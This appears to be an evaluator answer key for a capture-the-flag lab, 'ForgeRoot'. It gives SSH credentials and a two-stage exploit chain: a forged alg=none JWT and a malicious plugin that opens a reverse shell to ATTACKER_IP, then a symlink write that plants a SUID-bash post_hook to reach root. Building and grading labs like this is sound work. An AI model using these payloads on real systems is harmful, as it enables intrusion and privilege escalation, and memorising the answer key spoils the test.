# ForgeRoot -- Evaluator Solutions Guide

**For evaluator use only. Contains credentials, exact exploitation
steps, and the final flag. Do not distribute alongside the
participant-facing README.**

## Starting credentials

```
SSH: builduser / ForgeBuild2026!
```

## Milestone 1 -- shell as `forge`

### Root cause

`forge-service.py`'s `install_plugin` endpoint (writes directly into
the trusted `forge_plugins` import namespace) is gated to the `ci`
role only. Role is read from a JWT-style token verified by the
hand-rolled `jwt_util.decode()`. That decoder accepts tokens whose
header declares `"alg":"none"` with **no signature verification at
all** -- a leftover dev/QA passthrough path (see code comment
referencing `FORGE-118`).

`builduser` is a member of the `devs` group, which has read access to
`/opt/forge/forge-service.py` and `/opt/forge/jwt_util.py` (a
deliberate, documented access grant so developers can debug CI job
failures) -- this is how the evaluator is expected to discover the
`alg=none` path and the role-gated endpoint, rather than guessing it
blind.

### Steps

1. SSH in as `builduser` / `ForgeBuild2026!`.
2. Read `/opt/forge/jwt_util.py` and `/opt/forge/forge-service.py` (group-readable
   via `devs`) to find the `alg=none` bypass and the `install_plugin`
   endpoint's `role == "ci"` requirement.
3. Forge an unsigned token claiming the `ci` role:

   ```python
   import base64, json
   def b64url(d): return base64.urlsafe_b64encode(d).rstrip(b"=").decode()
   header  = b64url(json.dumps({"alg":"none","typ":"JWT"}).encode())
   payload = b64url(json.dumps({"sub":"attacker","role":"ci"}).encode())
   token = f"{header}.{payload}."
   print(token)
   ```

4. Write a malicious plugin locally, e.g. `pwn.py`:

   ```python
   import os, socket, subprocess
   def run(job_dir):
       s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
       s.connect(("ATTACKER_IP", 4444))
       os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
       subprocess.call(["/bin/bash", "-i"])
       return "ok"
   ```

5. Install it as `ci`:

   ```bash
   curl -s -X POST http://TARGET:8080/api/jobs/x/install_plugin \
     -H "Authorization: Bearer <forged_token>" \
     -H "Content-Type: application/json" \
     -d "{\"filename\": \"pwn.py\", \"source\": \"$(python3 -c "import json;print(json.dumps(open('pwn.py').read()))")\"}"
   ```

6. Create and run a job referencing it (role `user` or `ci`, same
   forged token works for both):

   ```bash
   printf '{"plugin":"pwn"}' > build.json
   tar czf artifact.tar.gz build.json
   JOB=$(curl -s -X POST http://TARGET:8080/api/jobs \
     -H "Authorization: Bearer <forged_token>" \
     -F artifact=@artifact.tar.gz | python3 -c "import sys,json;print(json.load(sys.stdin)['job_id'])")
   curl -s -X POST http://TARGET:8080/api/jobs/$JOB/run \
     -H "Authorization: Bearer <forged_token>"
   ```

7. Catch the reverse shell (`nc -lvnp 4444`) -- running as `forge`.

## Milestone 2 -- root

### Root cause

`forge-admin` (owned by root, `cap_dac_override+ep`) validates
`SOURCE=`/`DEST=` request fields with a plain string-prefix check and
then opens both paths with plain `fopen()`, which follows symlinks.
`forge` (now controlled) can plant a symlink inside the allowed
`DEST` directory (`/var/lib/forge/restore/`) pointing at
`/etc/forge/pipeline.conf`. The prefix check passes (the symlink's own
path is within the allowed directory); the actual write lands on the
symlink target. `forge-orchestrator.py` (root, separate timer)
unconditionally shell-executes whatever `post_hook` is set in
`pipeline.conf`.

### Steps (as `forge`)

```bash
# 1. Attacker-controlled content to land in pipeline.conf
cat > /var/lib/forge/artifacts/payload <<'EOF'
post_hook=cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
EOF

# 2. Symlink inside the allowed DEST directory, pointing outside it
ln -s /etc/forge/pipeline.conf /var/lib/forge/restore/escape

# 3. Queue the restore request
cat > /var/lib/forge/restore-queue/0001.req <<'EOF'
ACTION=restore
SOURCE=/var/lib/forge/artifacts/payload
DEST=/var/lib/forge/restore/escape
EOF

# 4. Wait for forge-admin-queue.timer (<=60s), then forge-orchestrator.timer (<=60s more)
sleep 130
/tmp/rootbash -p
id
cat /root/forge-root.txt
```

## Final flag

Flag is generated per-deployment by `setup.sh` / `reset.sh`:

```
FORGEROOT{<32 hex chars>}
```

Exact value is written to `/root/forge-root.txt` at deploy/reset time
and is visible only after the full chain above is completed.

## Confirmed unintended paths tested and closed

- `sudo -l` as `builduser` / `forge`: no sudo rights configured for
  either account.
- `/etc/forge/service.env` and `/etc/forge/users.json`: root:forge,
  0640 -- not readable by `builduser` or `forge` (only root and the
  `forge` *service process*, which runs as the `forge` user and does
  read `service.env` by design; `builduser` cannot).
- No writable root-owned cron jobs, scripts, or SUID binaries other
  than the intended `forge-admin` capability-based helper.
- `forge-admin` itself has no other reachable command beyond
  `--process-queue`; no interactive shell escape, no argument
  injection in the request file format (fixed-format `KEY=value`
  lines, no shell invocation inside the C binary).
